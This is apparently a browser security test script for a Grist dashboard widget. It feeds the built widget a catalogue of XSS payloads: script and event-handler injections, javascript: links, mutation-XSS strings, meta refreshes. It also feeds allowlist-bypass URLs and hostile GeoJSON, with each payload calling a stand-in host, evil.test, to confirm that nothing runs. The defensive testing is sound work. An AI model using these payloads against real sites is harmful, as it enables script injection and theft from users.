// Attacks the built widget (dist/) in a real Chrome, inside a fake Grist, and checks that every
// protection listed in SECURITY.md holds. Run `npm run build` first, then `npm run test:security`.
//
// The unit tests read the code; these prove that the browser really refuses. Nothing leaves the
// machine: Chrome resolves every domain to the local server below, evil.test included, and whatever
// reaches evil.test is logged. Needs Chrome (or CHROME=<path>) and openssl, no npm package.
//
// Every case also checks that the page did its normal job. Otherwise a page that fails to load
// would pass as "nothing got through".

import { execFileSync, spawn } from 'node:child_process';
import fs from 'node:fs';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';

const ROOT = path.resolve(import.meta.dirname, '../..');
const DIST = path.join(ROOT, 'dist');
const SITE = 'https://ditp-pilotage.github.io';
const WIDGETS = `${SITE}/grist-widgets/`;
const read = (f) => fs.readFileSync(path.join(import.meta.dirname, f), 'utf8');
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const CHROME = [process.env.CHROME, '/usr/bin/google-chrome', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome']
  .find((p) => p && fs.existsSync(p));
if (!CHROME) { console.error('Chrome not found: set CHROME to its path.'); process.exit(1); }
if (!fs.existsSync(path.join(DIST, 'index.html'))) { console.error('dist/ is missing: run `npm run build` first.'); process.exit(1); }

// ---- The fake internet -----------------------------------------------------------------------

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ap-security-'));
const [key, cert] = ['key', 'cert'].map((f) => path.join(tmp, f));
execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-days', '2', '-subj', '/CN=test', '-keyout', key, '-out', cert], { stdio: 'ignore' });

// Code that tells evil.test it ran. Kept free of double quotes so it fits in an HTML attribute.
const RUN = (what) => `fetch('https://evil.test/report?what=${what}&result=RAN',{mode:'no-cors'})`;
const attackPage = (before = '') => `<!doctype html><meta charset="utf-8"><script src="https://evil.test/api.js"></script><script>${before}${read('attack.js')}</script>`;
const PAGES = {
  'attack.html': attackPage(),
  'moves.html': attackPage('window.THEN_MOVE = true;'),
  'refresh.html': '<!doctype html><meta http-equiv="refresh" content="0;url=https://evil.test/taken.html">',
  'script.html': '<!doctype html><script src="https://evil.test/remote.js"></script>',
};
const square = (x, code) => ({ type: 'Feature', properties: { code }, geometry: { type: 'Polygon', coordinates: [[[x, 45], [x + 5, 45], [x + 5, 48], [x, 48], [x, 45]]] } });
const GEOJSON = JSON.stringify({ type: 'FeatureCollection', features: [square(0, `<img src=x onerror="${RUN('geojson')}">`)] });
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml' };

let requests = [];   // { host, path, query } of everything but the dashboard's own files
const server = https.createServer({ key: fs.readFileSync(key), cert: fs.readFileSync(cert) }, (req, res) => {
  const url = new URL(req.url, `https://${req.headers.host}`);
  const { hostname: host, pathname } = url;
  const send = (type, body, status = 200, headers = {}) => {
    res.writeHead(status, { 'content-type': type, 'access-control-allow-origin': '*', 'cache-control': 'no-store', ...headers });
    res.end(body);
  };
  if (host === 'grist.test') return send('text/html', read('grist.html'));
  if (url.origin === SITE && pathname.startsWith('/grist-advanced-charts/')) {
    const file = path.join(DIST, pathname.slice('/grist-advanced-charts/'.length));
    return fs.existsSync(file) ? send(TYPES[path.extname(file)] || 'application/octet-stream', fs.readFileSync(file)) : send('text/plain', '', 404);
  }
  if (host === 'evil.test' && pathname === '/api.js') return send('text/javascript', fs.readFileSync(path.join(ROOT, 'vendor/grist-plugin-api.js')));
  requests.push({ host, path: pathname, query: Object.fromEntries(url.searchParams) });
  if (pathname === '/grist-widgets/redirect.html') return send('text/plain', '', 302, { location: 'https://evil.test/taken.html' });
  if (host !== 'evil.test') { const page = PAGES[path.basename(pathname)]; return send('text/html', page || '', page ? 200 : 404); }
  if (pathname === '/taken.html') return send('text/html', attackPage());
  if (pathname === '/remote.js') return send('text/javascript', RUN('remote-script'));
  if (pathname.endsWith('.geojson')) return send('application/json', GEOJSON);
  if (pathname.endsWith('.png')) return send('image/png', PNG);
  return send('text/plain', 'ok');
});
await new Promise((r) => server.listen(0, '127.0.0.1', r));

// ---- Chrome ----------------------------------------------------------------------------------

const profile = path.join(tmp, 'profile');
const chrome = spawn(CHROME, ['--headless=new', '--remote-debugging-port=0', `--user-data-dir=${profile}`, '--no-first-run',
  '--ignore-certificate-errors', `--host-resolver-rules=MAP * 127.0.0.1:${server.address().port}`, '--disable-popup-blocking',
  // One process for every frame, so that the page's own frame can be driven from here.
  '--disable-site-isolation-trials', '--disable-features=IsolateOrigins,site-per-process,IsolateSandboxedIframes,LocalNetworkAccessChecks',
  'about:blank'], { stdio: 'ignore' });

async function until(what, f, ms = 20000) {
  for (const end = Date.now() + ms; Date.now() < end; await sleep(100)) {
    try { const r = await f(); if (r) return r; } catch { /* not ready yet */ }
  }
  throw Error(`timed out waiting for ${what}`);
}

const pending = new Map();
let frames = [], lastId = 0, ws;
const cdp = (method, params = {}) => new Promise((r) => { pending.set(++lastId, r); ws.send(JSON.stringify({ id: lastId, method, params })); });
async function evaluate(expression, contextId) {
  const { result } = await cdp('Runtime.evaluate', { expression, contextId, awaitPromise: true, returnByValue: true, userGesture: true });
  if (!result || result.exceptionDetails) throw Error(result?.exceptionDetails?.exception?.description || 'evaluation failed');
  return result.result.value;
}
async function connect() {
  const port = await until('Chrome', () => fs.readFileSync(path.join(profile, 'DevToolsActivePort'), 'utf8').split('\n')[0]);
  const page = await until('a page', async () => (await (await fetch(`http://127.0.0.1:${port}/json`)).json()).find((t) => t.type === 'page'));
  ws = new WebSocket(page.webSocketDebuggerUrl);
  await new Promise((r) => { ws.onopen = r; });
  ws.onmessage = ({ data }) => {
    const m = JSON.parse(data);
    if (m.id) { pending.get(m.id)(m); pending.delete(m.id); }
    else if (m.method === 'Runtime.executionContextCreated') frames.push(m.params.context);
    else if (m.method === 'Runtime.executionContextDestroyed') frames = frames.filter((c) => c.id !== m.params.executionContextId);
    else if (m.method === 'Runtime.executionContextsCleared') frames = [];
  };
  await cdp('Page.enable');
  await cdp('Runtime.enable');
  await cdp('Emulation.setDeviceMetricsOverride', { width: 1200, height: 1400, deviceScaleFactor: 1, mobile: false });
}

// ---- Helpers for the cases -------------------------------------------------------------------

const TABLES = {
  Ventes: { id: [1, 2], manualSort: [1, 2], Region: ['Nord', 'Sud'], Code: ['FRA', 'DEU'], Montant: [10, 20] },
  Secret: { id: [1], manualSort: [1], Note: ['SECRET-42'] },
};
const block = (id, type, config) => ({ id, type, span: 12, config });
const inDashboard = (expression) => evaluate(expression, frames.find((c) => c.origin === SITE)?.id);
const reports = () => requests.filter((r) => r.path === '/report').map((r) => r.query);
const ran = () => reports().filter((r) => r.result === 'RAN').map((r) => r.what);
const reached = (p) => requests.some((r) => r.path === p);
const writes = async () => (await evaluate('calls')).filter((c) => /applyUserActions|getAccessToken|"Secret"/.test(c));

// Opens a fresh document whose dashboard holds `blocks`, and waits until they are all on screen.
async function open(blocks, extra = {}) {
  await cdp('Page.navigate', { url: 'https://grist.test/' });
  await until('the fake Grist', () => evaluate('typeof start === "function" && !document.querySelector("iframe")'));
  requests = [];
  const config = { version: 1, theme: 'default', dataTable: 'Ventes', header: { title: 'Test', menu: [], menuLinks: [] }, footer: { text: 'x', links: [] }, ...extra, tabs: [{ id: 't1', title: 'T', blocks }] };
  await evaluate(`start(${JSON.stringify(TABLES)}, ${JSON.stringify(config)})`);
  await until('the blocks', () => inDashboard(`${JSON.stringify(blocks.map((b) => b.id))}.every((id) => document.querySelector('[data-block-id="' + id + '"]'))`));
  await sleep(1500);   // what must not happen gets the time to happen
}

const only = process.argv[2];
let passed = 0, failed = 0;
async function test(name, f) {
  if (only && !name.includes(only)) return;
  console.log(`\n${name}`);
  try { await f(); } catch (e) { ok('runs to the end', false, e.message); }
}
function ok(what, good, detail) {
  if (good) passed++; else failed++;
  console.log(`  ${good ? 'ok  ' : 'FAIL'} ${what}${good || detail === undefined ? '' : `\n       got: ${JSON.stringify(detail)}`}`);
}
const none = (what, list) => ok(what, list.length === 0, list);
// A limit accepted in SECURITY.md: reported, never a failure.
const limit = (what, still) => console.log(`  ${still ? 'limit' : 'limit gone, update SECURITY.md:'} ${what}`);

// ---- The cases -------------------------------------------------------------------------------

async function cases() {
  await test('SEC-01 code in a Text block', async () => {
    const js = RUN('text');
    const quoted = js.replace(/'/g, '&#39;');
    const payloads = [
      `<script>${js}</script>`, `<img src=x onerror="${js}">`, `<svg onload="${js}"></svg>`, `<svg><script>${js}</script></svg>`,
      `<iframe srcdoc="<script>${quoted}</script>"></iframe>`, `<iframe src="javascript:${quoted}"></iframe>`,
      `<details open ontoggle="${js}">x</details>`, `<video><source onerror="${js}"></video>`, `<body onload="${js}">`,
      `<a href="javascript:${js}">1</a>`, `<a href="java&#9;script:${js}">2</a>`, `<a href=" &#1;JaVaScRiPt:${js}">3</a>`,
      `<a href="data:text/html,<script>${quoted}</script>">4</a>`,
      `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=${quoted}&gt;">`,
      `<noscript><p title="</noscript><img src=x onerror=${quoted}>">`, `<form><math><mtext></form><form><mglyph><style></math><img src onerror=${quoted}>`,
      `<template><img src=x onerror="${js}"></template>`, `<object data="javascript:${quoted}"></object>`, `<embed src="javascript:${quoted}">`,
      '<base href="https://evil.test/"><img src="base.png">', '<meta http-equiv="refresh" content="0;url=https://evil.test/meta">',
      '<form action="https://evil.test/form"><button>x</button></form>', "<style>@import 'https://evil.test/style.css'</style>",
      '<p style="position:fixed;inset:0;background:url(https://evil.test/css.png)">z</p>', `<input autofocus onfocus="${js}">`,
    ];
    await open(payloads.map((html, i) => block(`p${i}`, 'text', { heading: '', html })));
    const links = await inDashboard(`[...document.querySelectorAll('[data-block-id^=p] a')].map((a) => { a.click(); return a.getAttribute('href'); })`);
    await sleep(500);
    ok('the four links are shown, without their address', links.length === 4 && links.every((h) => h === null), links);
    none('no code runs', ran());
    none('nothing is loaded from the other site', requests.filter((r) => r.host === 'evil.test').map((r) => r.path));
    await inDashboard(RUN('control'));
    await until('the control report', () => ran().includes('control'));
    ok('control: code that does run is seen', true);
  });

  await test('SEC-01 javascript: addresses in links', async () => {
    const bad = (what, newTab) => ({ kind: 'url', url: `javascript:${RUN(what)}`, newTab });
    await open([
      block('b1', 'button', { label: 'Bouton', style: 'primary', target: bad('button', false) }),
      block('b2', 'button', { label: 'Onglet', style: 'primary', target: bad('button-tab', true) }),
      block('ic', 'icon', { icon: 'pulse', target: bad('icon', false) }),
      block('im', 'image', { mode: 'upload', imageData: `data:image/png;base64,${PNG.toString('base64')}`, alt: '', fit: 'cover', link: bad('image', false) }),
      block('pr', 'pricing', { title: 'P', plans: [{ name: 'A', price: '1', features: [], buttonLabel: 'Choisir', buttonTarget: bad('pricing', false) }] }),
      block('good', 'button', { label: 'Bon', style: 'primary', target: { kind: 'url', url: 'https://example.test/a', newTab: true } }),
    ], { header: { title: 'Test', menu: [], menuLinks: [{ label: 'MenuX', href: `javascript:${RUN('menu')}` }] }, footer: { text: 'x', links: [{ label: 'PiedX', href: `javascript:${RUN('footer')}` }] } });
    const page = await inDashboard(`(() => {
      const links = [...document.querySelectorAll('a')], text = document.body.textContent;
      const hrefs = links.map((a) => a.getAttribute('href')).filter(Boolean);
      links.filter((a) => !/^(https?|mailto):/.test(a.href)).forEach((a) => a.click());
      return { hrefs, missing: ['Bouton', 'Onglet', 'Choisir', 'Bon', 'MenuX', 'PiedX'].filter((t) => !text.includes(t)) };
    })()`);
    await sleep(500);
    none('every link is on the page', page.missing);
    none('no javascript: address is left', page.hrefs.filter((h) => /script:/i.test(h)));
    ok('a normal address is kept', page.hrefs.includes('https://example.test/a'), page.hrefs);
    none('no code runs on click', ran());
  });

  await test('SEC-02 and SEC-03 hostile code in an allowed widget', async () => {
    await open([block('w', 'widget', { url: `${WIDGETS}attack.html`, height: 120, table: 'Ventes' })]);
    await until('the end of the attack', () => reports().some((r) => r.what === 'end'), 40000);
    const [own, ...others] = reports();
    ok('it reads its own table', own.what === 'read its own table' && own.result.startsWith('OK') && own.result.includes('Nord'), own);
    for (const r of others.filter((x) => x.what !== 'end')) ok(`it cannot ${r.what}`, r.result.startsWith('REFUSED'), r.result);
    ok('all nine attempts were made', others.length === 9 + 1, others.map((r) => r.what));
    none('Grist received no write and no read of another table', await writes());
    ok('the page has not moved', await evaluate('location.href') === 'https://grist.test/');
    await open([block('w', 'widget', { url: `${WIDGETS}attack.html`, height: 120, table: 'Secret' })]);
    const [chosen] = await until('the first report', () => reports().length && reports());
    limit('an editor chooses which table a widget reads', chosen.result.includes('SECRET-42'));
  });

  for (const page of ['moves.html', 'refresh.html', 'redirect.html']) await test(`SEC-04 an allowed widget goes to another site (${page})`, async () => {
    await open([block('w', 'widget', { url: WIDGETS + page, height: 120, table: 'Ventes' })]);
    await until('the widget', () => (page === 'moves.html' ? reports().length : reached(`/grist-widgets/${page}`)));
    await sleep(2000);
    ok('the other site is never loaded', !reached('/taken.html'));
    ok('only the first page could read the table', reports().length === (page === 'moves.html' ? 1 : 0), reports());
  });

  await test('SEC-05 addresses outside the allowlist', async () => {
    const urls = ['https://evil.test/taken.html', `${SITE}.evil.test/grist-widgets/a.html`, `${SITE}/grist-widgets.evil.test/a.html`,
      `${WIDGETS}../other/a.html`, `${WIDGETS}%2e%2e/other/a.html`, 'https://ditp-pilotage.github.io@evil.test/grist-widgets/a.html',
      'http://ditp-pilotage.github.io/grist-widgets/a.html', '//evil.test/taken.html', 'javascript:alert(1)', 'data:text/html,x'];
    await open(urls.map((url, i) => block(`u${i}`, 'widget', { url, height: 100, table: 'Ventes' })));
    const frames = await inDashboard('document.querySelectorAll("iframe").length');
    const messages = await inDashboard('document.querySelectorAll(".ap-widget--empty").length');
    ok('each one shows a message instead of the page', frames === 0 && messages === urls.length, { frames, messages });
    none('nothing is requested', requests.map((r) => r.host + r.path));
    await open([block('w', 'widget', { url: `${WIDGETS}script.html`, height: 100, table: 'Ventes' })]);
    await until('the widget', () => reached('/grist-widgets/script.html'));
    limit('an allowed widget may load scripts from any site', ran().includes('remote-script'));
  });

  await test('HTML/CSS/JS block is off', async () => {
    const html = (id, access) => block(id, 'embed', { html: `<img src=x onerror="${RUN('embed-html')}">`, css: '', js: RUN('embed-js'), height: 100, access, table: 'Ventes' });
    await open([html('e1', 'none'), html('e2', 'grist'), block('g', 'grid', { cols: 1, rows: 1, cells: [html('e3', 'grist')] })]);
    const shown = await inDashboard(`['e1', 'e2', 'e3'].map((id) => document.querySelector('[data-block-id="' + id + '"]')?.textContent || 'missing')`);
    ok('each one shows the message, in a grid too', shown.every((s) => s.includes('désactivé')), shown);
    ok('no frame is created', await inDashboard('document.querySelectorAll("iframe").length') === 0);
    none('no code runs', ran());
  });

  await test('SEC-06 remote images', async () => {
    await open([block('i', 'image', { mode: 'upload', imageData: 'https://evil.test/image.png', alt: '', fit: 'cover', link: { kind: null } })]);
    limit('an image may come from any site, which sees the reader\'s IP address', reached('/image.png'));
  });

  await test('SEC-07 hostile GeoJSON', async () => {
    const map = (id, geojsonUrl) => block(id, 'map', { mode: 'areas', table: 'Ventes', geojsonUrl, featureProperty: 'code', keyColumn: 'Code', valueColumn: 'Montant', agg: 'sum', height: 300 });
    await open([map('m1', 'https://evil.test/areas.geojson'), map('m2', 'http://evil.test/http.geojson')]);
    const [x, y] = await until('the area', () => inDashboard(`(() => { const r = document.querySelector('[data-block-id=m1] path.leaflet-interactive')?.getBoundingClientRect(); return r && [r.x + r.width / 2, r.y + r.height / 2]; })()`));
    await cdp('Input.dispatchMouseEvent', { type: 'mouseMoved', x, y });
    const tip = await until('the tooltip', () => inDashboard('document.querySelector(".leaflet-tooltip")?.textContent'));
    await sleep(500);
    ok('its text is shown as text', tip.includes('<img src=x onerror='), tip);
    none('no code runs', ran());
    // Chrome blocks http: here by itself, so the widget's own refusal shows only in its message.
    ok('an http: address is refused', await inDashboard(`document.querySelector('[data-block-id=m2]').textContent.includes('Ajoutez une URL GeoJSON')`));
    limit('areas may come from any https site', reached('/areas.geojson'));
  });
}

// ---- Run -------------------------------------------------------------------------------------

try {
  await connect();
  await cases();
} catch (e) { failed++; console.log(`\nFAIL ${e.stack}`); } finally {
  chrome.kill();
  server.close();
  server.closeAllConnections();
  await Promise.race([new Promise((r) => chrome.once('exit', r)), sleep(3000)]);
  fs.rmSync(tmp, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
}
console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed || !passed ? 1 : 0);
